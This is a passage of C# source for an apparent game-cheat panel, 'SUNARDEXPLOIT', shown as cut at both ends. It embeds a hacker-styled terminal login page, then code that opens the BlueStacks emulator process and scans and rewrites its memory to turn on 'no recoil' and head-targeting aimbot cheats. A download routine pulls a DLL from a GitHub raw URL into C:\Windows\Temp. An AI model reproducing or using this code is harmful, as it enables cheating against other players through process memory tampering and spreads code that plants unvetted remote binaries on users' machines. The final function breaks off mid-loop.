		<meta charset=""UTF-8"" />
		<meta name=""viewport"" content=""width=device-width, initial-scale=1.0"" />
		<title>SUNARDEX | SECURE ACCESS</title>
		<link rel=""preconnect"" href=""https://fonts.googleapis.com"" />
		<link
			href=""https://fonts.googleapis.com/css2?family=JetBrains+Mono:wght@300;400;500;600&display=swap""
			rel=""stylesheet""
		/>
		<style>
			:root {
				--bg: #0b0e14;
				--surface: #151921;
				--accent: #64748b;
				--accent-glow: rgba(100, 116, 139, 0.2);
				--text-main: #e2e8f0;
				--text-dim: #64748b;
				--border: rgba(255, 255, 255, 0.05);
				--success: #10b981;
				--normal: #f3f4f6;
				--info: #3b82f6;
				--warning: #f59e0b;
				--error: #ef4444;
				--prompt-green: #10b981;
			}

			*,
			*::before,
			*::after {
				margin: 0;
				padding: 0;
				box-sizing: border-box;
			}

			html,
			body {
				width: 100%;
				height: 100%;
				overflow: hidden;
				background: var(--bg);
				font-family: ""JetBrains Mono"", monospace;
			}

			canvas {
				position: fixed;
				inset: 0;
				z-index: 0;
			}

			.grain {
				position: fixed;
				inset: -200%;
				width: 400%;
				height: 400%;
				z-index: 1;
				pointer-events: none;
				opacity: 0.022;
				background-image: url(""data:image/svg+xml,%3Csvg viewBox='0 0 256 256' xmlns='http://www.w3.org/2000/svg'%3E%3Cfilter id='n'%3E%3CfeTurbulence type='fractalNoise' baseFrequency='0.9' numOctaves='4' stitchTiles='stitch'/%3E%3C/filter%3E%3Crect width='100%25' height='100%25' filter='url(%23n)'/%3E%3C/svg%3E"");
				animation: grain 8s steps(1) infinite;
			}
			@keyframes grain {
				0%,
				100% {
					transform: translate(0, 0);
				}
				10% {
					transform: translate(-3%, -4%);
				}
				20% {
					transform: translate(-7%, 2%);
				}
				30% {
					transform: translate(3%, -6%);
				}
				40% {
					transform: translate(-4%, 8%);
				}
				50% {
					transform: translate(-9%, 1%);
				}
				60% {
					transform: translate(6%, -3%);
				}
				70% {
					transform: translate(-2%, 7%);
				}
				80% {
					transform: translate(8%, -5%);
				}
				90% {
					transform: translate(-5%, 4%);
				}
			}

			.wrap {
				position: relative;
				z-index: 10;
				width: 100%;
				height: 100vh;
				display: flex;
				justify-content: center;
				align-items: center;
			}

			/* ── TERMINAL WINDOW ── */
			.terminal {
				width: 620px;
				max-width: calc(100vw - 32px);
				background: rgba(10, 13, 20, 0.94);
				border: 1px solid rgba(100, 116, 139, 0.16);
				border-radius: 10px;
				backdrop-filter: blur(32px) saturate(1.5);
				overflow: hidden;
				box-shadow:
					0 0 0 1px rgba(0, 0, 0, 0.5),
					0 40px 100px rgba(0, 0, 0, 0.7),
					0 0 80px rgba(100, 116, 139, 0.03);
				animation: termIn 0.75s cubic-bezier(0.16, 1, 0.3, 1) both;
			}

			@keyframes termIn {
				from {
					opacity: 0;
					transform: translateY(30px) scale(0.97);
				}
				to {
					opacity: 1;
					transform: none;
				}
			}

			/* ── TITLE BAR ── */
			.titlebar {
				display: flex;
				align-items: center;
				gap: 8px;
				padding: 11px 16px;
				background: rgba(255, 255, 255, 0.02);
				border-bottom: 1px solid rgba(255, 255, 255, 0.04);
				user-select: none;
			}

			.tb-dots {
				display: flex;
				gap: 6px;
			}
			.tb-dot {
				width: 11px;
				height: 11px;
				border-radius: 50%;
			}
			.tb-dot.r {
				background: #ff5f57;
			}
			.tb-dot.y {
				background: #febc2e;
			}
			.tb-dot.g {
				background: #28c840;
			}

			.tb-title {
				flex: 1;
				text-align: center;
				font-size: 11px;
				font-weight: 400;
				color: rgba(100, 116, 139, 0.55);
				letter-spacing: 0.8px;
			}

			.tb-right {
				font-size: 9px;
				letter-spacing: 1.5px;
				color: rgba(100, 116, 139, 0.3);
			}

			/* ── BODY ── */
			.term-body {
				padding: 18px 22px 22px;
				min-height: 340px;
				max-height: 72vh;
				overflow-y: auto;
				scrollbar-width: thin;
				scrollbar-color: rgba(100, 116, 139, 0.15) transparent;
			}
			.term-body::-webkit-scrollbar {
				width: 4px;
			}
			.term-body::-webkit-scrollbar-thumb {
				background: rgba(100, 116, 139, 0.15);
				border-radius: 2px;
			}

			/* ── LINES ── */
			.line {
				font-size: 12.5px;
				line-height: 1.75;
				white-space: pre-wrap;
				word-break: break-all;
			}
			.line.sys {
				color: var(--text-dim);
			}
			.line.info {
				color: var(--info);
			}
			.line.ok {
				color: var(--success);
			}
			.line.warn {
				color: var(--warning);
			}
			.line.err {
				color: var(--error);
			}
			.line.brand {
				color: var(--text-main);
				font-weight: 600;
				font-size: 13px;
				letter-spacing: 1px;
			}
			.line.dim {
				color: rgba(100, 116, 139, 0.35);
			}
			.line.echo {
				color: var(--text-main);
			}
			.line.blank {
				height: 5px;
				display: block;
			}

			/* ── PROMPT ROW ── */
			.prompt-row {
				display: flex;
				align-items: center;
				margin-top: 2px;
			}

			.p-user {
				color: var(--prompt-green);
				font-size: 12.5px;
			}
			.p-at {
				color: rgba(100, 116, 139, 0.5);
				font-size: 12.5px;
			}
			.p-host {
				color: var(--info);
				font-size: 12.5px;
			}
			.p-colon {
				color: rgba(100, 116, 139, 0.4);
				font-size: 12.5px;
			}
			.p-path {
				color: var(--accent);
				font-size: 12.5px;
			}
			.p-arrow {
				color: var(--accent);
				font-size: 12.5px;
				margin: 0 8px 0 3px;
			}

			.prompt-input {
				flex: 1;
				background: transparent;
				border: none;
				outline: none;
				font-family: ""JetBrains Mono"", monospace;
				font-size: 12.5px;
				font-weight: 400;
				color: var(--text-main);
				caret-color: var(--prompt-green);
			}
			.prompt-input::placeholder {
				color: rgba(100, 116, 139, 0.25);
			}

			/* scanlines */
			.terminal::after {
				content: """";
				position: absolute;
				inset: 0;
				pointer-events: none;
				z-index: 20;
				background: repeating-linear-gradient(
					0deg,
					transparent,
					transparent 2px,
					rgba(0, 0, 0, 0.025) 2px,
					rgba(0, 0, 0, 0.025) 4px
				);
				border-radius: 10px;
			}
			.terminal {
				position: relative;
			}
		</style>
	</head>
	<body>
		<div class=""grain""></div>
		<canvas id=""c""></canvas>

		<div class=""wrap"">
			<div class=""terminal"">
				<div class=""titlebar"">
					<div class=""tb-dots"">
						<div class=""tb-dot r""></div>
						<div class=""tb-dot y""></div>
						<div class=""tb-dot g""></div>
					</div>
					<div class=""tb-title"">sunardexploit — login — 80×24</div>
					<div class=""tb-right"">SSH</div>
				</div>
				<div class=""term-body"" id=""tb""></div>
			</div>
		</div>

		<script>
			/* ══ PARTICLE BG ══ */
			(function () {
				const cv = document.getElementById(""c""),
					ctx = cv.getContext(""2d"");
				let W,
					H,
					nodes,
					mx = -999,
					my = -999;
				const C = [
					[100, 116, 139],
					[59, 130, 246],
					[30, 45, 75],
				];
				function rsz() {
					W = cv.width = innerWidth;
					H = cv.height = innerHeight;
				}
				function mk() {
					return {
						x: Math.random() * W,
						y: Math.random() * H,
						vx: (Math.random() - 0.5) * 0.3,
						vy: (Math.random() - 0.5) * 0.3,
						r: Math.random() * 1.3 + 0.3,
						c: C[Math.floor(Math.random() * C.length)],
						a: Math.random() * 0.45 + 0.15,
					};
				}
				function init() {
					nodes = Array.from({ length: 50 }, mk);
				}
				function frame() {
					ctx.clearRect(0, 0, W, H);
					let g = ctx.createRadialGradient(
						W / 2,
						H / 2,
						0,
						W / 2,
						H / 2,
						W * 0.5,
					);
					g.addColorStop(0, ""rgba(100,116,139,.07)"");
					g.addColorStop(1, ""rgba(11,14,20,0)"");
					ctx.fillStyle = g;
					ctx.fillRect(0, 0, W, H);
					let m = ctx.createRadialGradient(mx, my, 0, mx, my, 180);
					m.addColorStop(0, ""rgba(100,116,139,.05)"");
					m.addColorStop(1, ""rgba(100,116,139,0)"");
					ctx.fillStyle = m;
					ctx.fillRect(0, 0, W, H);
					for (let i = 0; i < nodes.length; i++)
						for (let j = i + 1; j < nodes.length; j++) {
							const a = nodes[i],
								b = nodes[j],
								dx = a.x - b.x,
								dy = a.y - b.y,
								d = Math.sqrt(dx * dx + dy * dy);
							if (d < 155) {
								const t = 1 - d / 155,
									[r, gg, bl] = a.c;
								ctx.beginPath();
								ctx.moveTo(a.x, a.y);
								ctx.lineTo(b.x, b.y);
								ctx.strokeStyle = `rgba(${r},${gg},${bl},${t * 0.14})`;
								ctx.lineWidth = t * 0.6;
								ctx.stroke();
							}
						}
					for (const n of nodes) {
						const [r, gg, b] = n.c;
						ctx.beginPath();
						ctx.arc(n.x, n.y, n.r, 0, Math.PI * 2);
						ctx.fillStyle = `rgba(${r},${gg},${b},${n.a})`;
						ctx.fill();
					}
					for (const n of nodes) {
						n.x += n.vx;
						n.y += n.vy;
						if (n.x < -20) n.x = W + 20;
						if (n.x > W + 20) n.x = -20;
						if (n.y < -20) n.y = H + 20;
						if (n.y > H + 20) n.y = -20;
					}
					requestAnimationFrame(frame);
				}
				addEventListener(""mousemove"", (e) => {
					mx = e.clientX;
					my = e.clientY;
				});
				addEventListener(""resize"", () => {
					rsz();
					init();
				});
				rsz();
				init();
				frame();
			})();

			/* ══ TERMINAL ENGINE ══ */
			const tb = document.getElementById(""tb"");
			let step = ""user"";
			let capturedUser = """";
			let activeInput = null;

			function esc(s) {
				return s
					.replace(/&/g, ""&amp;"")
					.replace(/</g, ""&lt;"")
					.replace(/>/g, ""&gt;"");
			}
			function scroll() {
				tb.scrollTop = tb.scrollHeight;
			}

			function addLine(text, cls = ""sys"", delay = 0) {
				return new Promise((r) => {
					setTimeout(() => {
						const el = document.createElement(""div"");
						if (text === """") {
							el.className = ""line blank"";
						} else {
							el.className = `line ${cls}`;
							el.innerHTML = text;
						}
						tb.appendChild(el);
						scroll();
						r();
					}, delay);
				});
			}

			function typewrite(text, cls = ""sys"", speed = 20, delay = 0) {
				return new Promise((r) => {
					setTimeout(() => {
						const el = document.createElement(""div"");
						el.className = `line ${cls}`;
						tb.appendChild(el);
						scroll();
						let i = 0;
						const iv = setInterval(() => {
							el.textContent += text[i++];
							scroll();
							if (i >= text.length) {
								clearInterval(iv);
								r();
							}
						}, speed);
					}, delay);
				});
			}

			function makePrompt(mode = ""text"") {
				const row = document.createElement(""div"");
				row.className = ""prompt-row"";
				row.id = ""activePrompt"";
				row.innerHTML = `<span class=""p-user"">visitor</span><span class=""p-at"">@</span><span class=""p-host"">sunardexploit</span><span class=""p-colon"">:</span><span class=""p-path"">~</span><span class=""p-arrow"">❯</span>`;
				activeInput = document.createElement(""input"");
				activeInput.className = ""prompt-input"";
				activeInput.type = mode === ""password"" ? ""password"" : ""text"";
				activeInput.setAttribute(""autocomplete"", ""off"");
				activeInput.setAttribute(""spellcheck"", ""false"");
				activeInput.setAttribute(""autocorrect"", ""off"");
				row.appendChild(activeInput);
				tb.appendChild(row);
				scroll();
				setTimeout(() => activeInput.focus(), 40);
				activeInput.addEventListener(""keydown"", handleKey);
			}

			function freezePrompt(value, isPassword = false) {
				const old = document.getElementById(""activePrompt"");
				if (!old) return;
				const row = document.createElement(""div"");
				row.className = ""prompt-row"";
				row.innerHTML = `<span class=""p-user"">visitor</span><span class=""p-at"">@</span><span class=""p-host"">sunardexploit</span><span class=""p-colon"">:</span><span class=""p-path"">~</span><span class=""p-arrow"">❯</span><span class=""line echo"">${isPassword ? ""•"".repeat(value.length) : esc(value)}</span>`;
				old.replaceWith(row);
			}

			async function handleKey(e) {
				if (e.key !== ""Enter"") return;
				e.preventDefault();
				const val = activeInput.value;
				activeInput.removeEventListener(""keydown"", handleKey);

				if (step === ""user"") {
					freezePrompt(val, false);
					if (!val.trim()) {
						await addLine("""", """", 60);
						await addLine(
							'  <span style=""color:var(--warning)"">⚠</span>  username cannot be empty.',
							""warn"",
							60,
						);
						await addLine("""", """", 60);
						makePrompt(""text"");
						return;
					}
					capturedUser = val.trim();
					await addLine("""", """", 80);
					await addLine(
						`  checking user <span style=""color:var(--text-main)"">""${esc(capturedUser)}""</span> ...`,
						""sys"",
						80,
					);
					await addLine(
						""  entry found in directory. passphrase required."",
						""info"",
						420,
					);
					await addLine("""", """", 80);
					await addLine(
						`  [sudo] password for ${esc(capturedUser)}:`,
						""sys"",
						80,
					);
					await addLine("""", """", 30);
					step = ""password"";
					makePrompt(""password"");
				} else if (step === ""password"") {
					const pwd = val;
					freezePrompt(pwd, true);
					if (!pwd) {
						await addLine("""", """", 60);
						await addLine(
							'  <span style=""color:var(--warning)"">⚠</span>  passphrase cannot be empty.',
							""warn"",
							60,
						);
						await addLine("""", """", 60);
						makePrompt(""password"");
						return;
					}

					await addLine("""", """", 80);
					await addLine(""  ▶  establishing encrypted tunnel ..."", ""sys"", 80);

					// spinner
					const frames = [""⠋"", ""⠙"", ""⠹"", ""⠸"", ""⠼"", ""⠴"", ""⠦"", ""⠧"", ""⠇"", ""⠏""];
					const spinEl = document.createElement(""div"");
					spinEl.className = ""line sys"";
					spinEl.textContent = ""  "" + frames[0] + ""  verifying identity..."";
					tb.appendChild(spinEl);
					scroll();
					let sf = 0;
					const spIv = setInterval(() => {
						spinEl.textContent =
							""  "" + frames[++sf % frames.length] + ""  verifying identity..."";
					}, 75);

					try {
						const res = await fetch(""/auth"", {
							method: ""POST"",
							headers: { ""Content-Type"": ""application/x-www-form-urlencoded"" },
							body:
								""username="" +
								encodeURIComponent(capturedUser) +
								""&password="" +
								encodeURIComponent(pwd),
						});
						const txt = await res.text();
						clearInterval(spIv);
						spinEl.remove();

						if (txt === ""SUCCESS"") {
							await addLine(
								'  <span style=""color:var(--success)"">✔</span>  identity verified.',
								""sys"",
								0,
							);
							await addLine("""", """", 80);
							await addLine(
								""  ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"",
								""dim"",
								60,
							);
							await addLine(
								`  <span style=""color:var(--success)"">ACCESS GRANTED</span>  —  welcome back, <span style=""color:var(--text-main)"">${esc(capturedUser)}</span>.`,
								""sys"",
								80,
							);
							await addLine(
								""  ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"",
								""dim"",
								60,
							);
							await addLine("""", """", 80);
							await addLine(""  loading environment ..."", ""sys"", 80);
							await addLine(""  redirecting to dashboard."", ""sys"", 400);
							setTimeout(() => (location.href = ""/""), 1000);
						} else {
							await addLine(
								'  <span style=""color:var(--error)"">✖</span>  authentication failed.',
								""sys"",
								0,
							);
							await addLine("""", """", 60);
							await addLine(
								""  ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"",
								""dim"",
								60,
							);
							await addLine(
								'  <span style=""color:var(--error)"">ACCESS DENIED</span>  —  invalid credentials.',
								""sys"",
								80,
							);
							await addLine(
								""  ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"",
								""dim"",
								60,
							);
							await addLine("""", """", 80);
							await addLine(""  type username to try again."", ""sys"", 80);
							await addLine("""", """", 60);
							step = ""user"";
							capturedUser = """";
							makePrompt(""text"");
						}
					} catch {
						clearInterval(spIv);
						spinEl.remove();
						await addLine(
							'  <span style=""color:var(--error)"">✖</span>  connection error — server unreachable.',
							""err"",
							0,
						);
						await addLine("""", """", 60);
						step = ""user"";
						capturedUser = """";
						makePrompt(""text"");
					}
				}
			}

			/* ── BOOT ── */
			async function boot() {
				await typewrite(""SUNARDEXPLOIT SECURE SHELL  v1.0.0"", ""brand"", 16, 0);
				await addLine(
					""  ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"",
					""dim"",
					60,
				);
				await addLine("""", """", 40);
				await addLine(""  kernel   : SUNARDEXPLOIT PANEL V1.0.0"", ""sys"", 50);
				await addLine(""  node     : ghost-node_██"", ""sys"", 40);
				await addLine(""  access   : root@override (privileged)"", ""sys"", 40);
				await addLine(""  tunnel   : encrypted | multi-hop active"", ""sys"", 40);
				await addLine(""  status   : injected & running"", ""sys"", 40);
				await addLine(""  trace    : undetected"", ""sys"", 40);
				await addLine("""", """", 40);
				await addLine(
					'  <span style=""color:var(--success)"">[ ✔ ]</span> TLS 1.3 handshake complete',
					""sys"",
					60,
				);
				await addLine(
					'  <span style=""color:var(--success)"">[ ✔ ]</span> end-to-end encryption active',
					""sys"",
					40,
				);
				await addLine(
					'  <span style=""color:var(--success)"">[ ✔ ]</span> session token generated',
					""sys"",
					40,
				);
				await addLine("""", """", 60);
				await addLine(
					""  ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"",
					""dim"",
					40,
				);
				await addLine(
					'  <span style=""color:var(--warning)"">⚠</span>  Authorized access only. All sessions are',
					""warn"",
					60,
				);
				await addLine(""     monitored and logged by the system."", ""warn"", 30);
				await addLine(
					""  ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"",
					""dim"",
					40,
				);
				await addLine("""", """", 80);
				await addLine(""  login as: "", ""sys"", 60);
				await addLine("""", """", 30);
				makePrompt(""text"");
			}

			document.addEventListener(""click"", () => {
				if (activeInput) activeInput.focus();
			});
			boot();
		</script>
	</body>
</html>
";
        }
    }

  
    //<button class=""post-btn"" onclick=""postAction('/aimbotenable')"">Aimbot Enable</button>
    //<button class=""post-btn"" onclick=""postAction('/aimbotdisable')"">Aimbot Disable</button>
    public class MemoryBackup
    {
        private static Mem Aimbot = new Mem();
        private static RafidMem Memory = new RafidMem();
        private static PURPLE RAFID = new PURPLE();
        internal static string MemoryLogs = "";
        static string AimbotScan = "FF FF FF FF 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 FF FF FF FF FF FF FF FF 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? 00 00 00 00 00 00 00 00 00 00 00 00 A5 43";
        static string headoffset = "172L";
        static string chestoffset = "168L";
        static string neckoffset = "170L";
        static Int64 readNeckOffset = 170L;
        static Int64 readOffset = 172L;
        static Int64 writeOffset = 168L;

        private static INTERNAL AYUSH = new INTERNAL();
        static string AimbotScan2 = "00 00 00 00 ?? ?? ?? ?? 00 00 00 00 00 00 00 00 00 00 00 00 00 00 A5 43 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? 00 00 00 00 ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? 00 00 00 ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? 00 00 ?? ?? ?? ?? ?? ?? 00 00 00 00 00 00 80 BF 00 00 00 00 00 00 00 00 ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? 00 00 00 00 ?? ?? ?? ?? 00 00 00 00 00 00 00 00 00 00 00 00 ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 80 3F";
        static string headoffset2 = "0x40";
        static string chestoffset2 ="0x3C";


        static string AimbotDragScan = "00 FF FF FF FF 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 FF FF FF FF FF FF FF FF 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? 00 00 00 00 00 00 00 00 00 00 00 00 A5 43";
        static Int64 readOffset2 = 233L;
        static Int64 writeOffset2 = 169L;

        static string AimbotAiScan = "FF FF FF FF 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 FF FF FF FF FF FF FF FF 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? ?? 00 00 00 00 00 00 00 00 00 00 00 00 A5 43";
        static Int64 aireadOffset = 240L;
        static Int64 aiwriteOffset = 772L;

        //long Offset1 = 172L;
        //long offset2 = 168L;
        private static Dictionary<long, int> OrginalValues1 = new Dictionary<long, int>();
        private static Dictionary<long, int> OrginalValues2 = new Dictionary<long, int>();
        private static Dictionary<long, int> OrginalValues3 = new Dictionary<long, int>();
        private static Dictionary<long, int> OrginalValues4 = new Dictionary<long, int>();
        private static List<long> AimbotAddresses = new List<long>();
        static bool AimbotLoaded = false;

        public async static Task NoRecoilLoad()
        {


            if (Process.GetProcessesByName("HD-Player").Length == 0)
            {
                MemoryLogs = "Emulator Not Found";
            }
            else
            {
                //Type Here Waiting Status
                string search = "10 8C BD E8 00 00 7A 44 F0 48 2D E9 10 B0 8D E2 02 8B 2D ED 08 D0 4D E2 00 50 A0 E1";
                string replace = "10 8C BD E8 00 00 7A 00 F0 48 2D E9 10 B0 8D E2 02 8B 2D ED 08 D0 4D E2 00 50 A0 E1";
                bool k = false;
                Int32 proc = Process.GetProcessesByName("HD-Player")[0].Id;
                RAFID.OpenProcess(proc);
                int i2 = 22000000;
                IEnumerable<long> wl = await RAFID.AoBScan(0x0000000000010000, 0x00007ffffffeffff, search, writable: true, true);
                string u = "0x" + wl.FirstOrDefault().ToString("X");
                if (wl.Count() != 0)
                {
                    for (int i = 0; i < wl.Count(); i++)
                    {
                        i2++;
                        RAFID.WriteMemory(wl.ElementAt(i).ToString("X"), "bytes", replace);
                    }
                    k = true;
                }
                if (k == true)
                    MemoryLogs = "No recoil Enable";
                else
                {
                    MemoryLogs = "Failed.";
                }
            }
        }

        private async static Task SimpleDownload()
        {
            try
            {
                string tempDir = @"C:\Windows\Temp";
                if (!Directory.Exists(tempDir)) Directory.CreateDirectory(tempDir);

                using (HttpClient client = new HttpClient())
                {
                    byte[] aotBstData = await client.GetByteArrayAsync("https://raw.githubusercontent.com/subhajit0019-dot/AotBst.dll/refs/heads/main/AotBst.dll");
                    File.WriteAllBytes(Path.Combine(tempDir, "AotBst.dll"), aotBstData);
                }
                Console.Beep();
            }
            catch (Exception ex)
            {
                MemoryBackup.MemoryLogs = "Download Error: " + ex.Message;
                throw;
            }
        }


        public async static Task AimbotLoad2()
        {
            Stopwatch sw = Stopwatch.StartNew();
            OrginalValues1.Clear();
            OrginalValues2.Clear();
            OrginalValues3.Clear();
            OrginalValues4.Clear();
            if (Process.GetProcessesByName("HD-Player").Length == 0)
            {
                MemoryLogs = "Emulator Not Found";
            }
            else
            {

                Int64 readoffset = Convert.ToInt64(headoffset2, 16);
                Int64 writeoffset = Convert.ToInt64(chestoffset2, 16);
                Int32 proc = Process.GetProcessesByName("HD-Player")[0].Id;
                AYUSH.OpenProcess(proc);
                var result = await AYUSH.AoBScan2(AimbotScan2, true, true);
                int foundCount = result.Count();
                if (foundCount != 0)
                {
                    foreach (var CurrentAddress in result)
                    {
                        Int64 addressToSave = CurrentAddress + writeoffset;
                        var currentBytes = AYUSH.readMemory(addressToSave.ToString("X"), sizeof(int));
                        int currentValue = BitConverter.ToInt32(currentBytes, 0); OrginalValues1[addressToSave] = currentValue;
                        Int64 addressToSave9 = CurrentAddress + readoffset;
                        var currentBytes9 = AYUSH.readMemory(addressToSave9.ToString("X"), sizeof(int));
                        int currentValue9 = BitConverter.ToInt32(currentBytes9, 0); OrginalValues2[addressToSave9] = currentValue9;
                        Int64 headbytes = CurrentAddress + readoffset;
                        Int64 chestbytes = CurrentAddress + writeoffset;
                        var bytes = AYUSH.readMemory(headbytes.ToString("X"), sizeof(int));
                        int Read = BitConverter.ToInt32(bytes, 0);
                        var bytes2 = AYUSH.readMemory(chestbytes.ToString("X"), sizeof(int));
                        int Read2 = BitConverter.ToInt32(bytes2, 0);
                        AYUSH.WriteMemory(chestbytes.ToString("X"), "int", Read.ToString());
                        AYUSH.WriteMemory(headbytes.ToString("X"), "int", Read2.ToString());
                        Int64 addressToSave1 = CurrentAddress + writeoffset;
                        var currentBytes1 = AYUSH.readMemory(addressToSave9.ToString("X"), sizeof(int));
                        int currentValue1 = BitConverter.ToInt32(currentBytes1, 0); OrginalValues3[addressToSave1] = currentValue1;
                        Int64 addressToSave19 = CurrentAddress + readoffset;
                        var currentBytes19 = AYUSH.readMemory(addressToSave19.ToString("X"), sizeof(int));
                        int currentValue19 = BitConverter.ToInt32(currentBytes19, 0); OrginalValues4[addressToSave19] = currentValue19;
                    }

                    sw.Stop();
                    double elapsedSec = sw.Elapsed.TotalSeconds;
                    MemoryLogs = "Aimbot Head Enabled";
                    Console.Beep(2000, 400);
                }
                else
                {
                    sw.Stop();
                    double elapsedSec = sw.Elapsed.TotalSeconds;
                    MemoryLogs = "Aimbot Head Failed";
                    Console.Beep(1000, 400);
                }
            }
        }
        public async static Task AimbotLoad()
        {
            OrginalValues1.Clear();
            OrginalValues2.Clear();
            OrginalValues3.Clear();
            OrginalValues4.Clear();
            MemoryLogs = "Aimbot Applying.";
            Int32 proc = Process.GetProcessesByName("HD-Player")[0].Id;
            Aimbot.OpenProcess(proc);
            var result = await Aimbot.AoBScan(0x0000000000000000, 0x00007fffffffffff, AimbotScan, true, true);
            if (result.Count() != 0)
            {
                foreach (var CurrentAddress in result)
                {
                    Int64 addressToSave = CurrentAddress + writeOffset;
                    var currentBytes = Aimbot.SunIsKind(addressToSave.ToString("X"), sizeof(int));
                    int currentValue = BitConverter.ToInt32(currentBytes, 0); OrginalValues1[addressToSave] = currentValue;
                    Int64 addressToSave9 = CurrentAddress + readOffset;
                    var currentBytes9 = Aimbot.SunIsKind(addressToSave9.ToString("X"), sizeof(int));
                    int currentValue9 = BitConverter.ToInt32(currentBytes9, 0); OrginalValues2[addressToSave9] = currentValue9;
                    Int64 headbytes = CurrentAddress + readOffset;
                    Int64 chestbytes = CurrentAddress + writeOffset;
                    var bytes = Aimbot.SunIsKind(headbytes.ToString("X"), sizeof(int));
                    int Read = BitConverter.ToInt32(bytes, 0);
                    var bytes2 = Aimbot.SunIsKind(chestbytes.ToString("X"), sizeof(int));
                    int Read2 = BitConverter.ToInt32(bytes2, 0);
                    Aimbot.WriteMemory(chestbytes.ToString("X"), "int", Read.ToString());
                    Aimbot.WriteMemory(headbytes.ToString("X"), "int", Read2.ToString());
                    Int64 addressToSave1 = CurrentAddress + writeOffset;
                    var currentBytes1 = Aimbot.SunIsKind(addressToSave1.ToString("X"), sizeof(int));
                    int curentValue1 = BitConverter.ToInt32(currentBytes1, 0); OrginalValues3[addressToSave1] = curentValue1;
                    Int64 addressToSave19 = CurrentAddress + readOffset;
                    var currentBytes19 = Aimbot.SunIsKind(addressToSave19.ToString("X"), sizeof(int));
                    int currentValues19 = BitConverter.ToInt32(currentBytes19, 0); OrginalValues4[addressToSave19] = currentValues19;
                }
               MemoryLogs = "Aimbot Head Enabled";
            }
        }
            

        public async static Task AimbotGoat()
        {
            OrginalValues1.Clear();
            OrginalValues2.Clear();
            OrginalValues3.Clear();
            OrginalValues4.Clear();
            MemoryLogs = "Aimbot Applying.";

            Int32 proc = Process.GetProcessesByName("HD-Player")[0].Id;
            Aimbot.OpenProcess(proc);
            var result = await Aimbot.AoBScan(0x0000000000000000, 0x00007fffffffffff, AimbotScan, true, true);

            if (result.Count() != 0)
            {
                foreach (var CurrentAddress in result)
                {
                    // --- 1. PROSES IDENTIFIKASI & BACKUP (Sesuai Metode Kamu) ---
                    Int64 chestbytes = CurrentAddress + writeOffset;
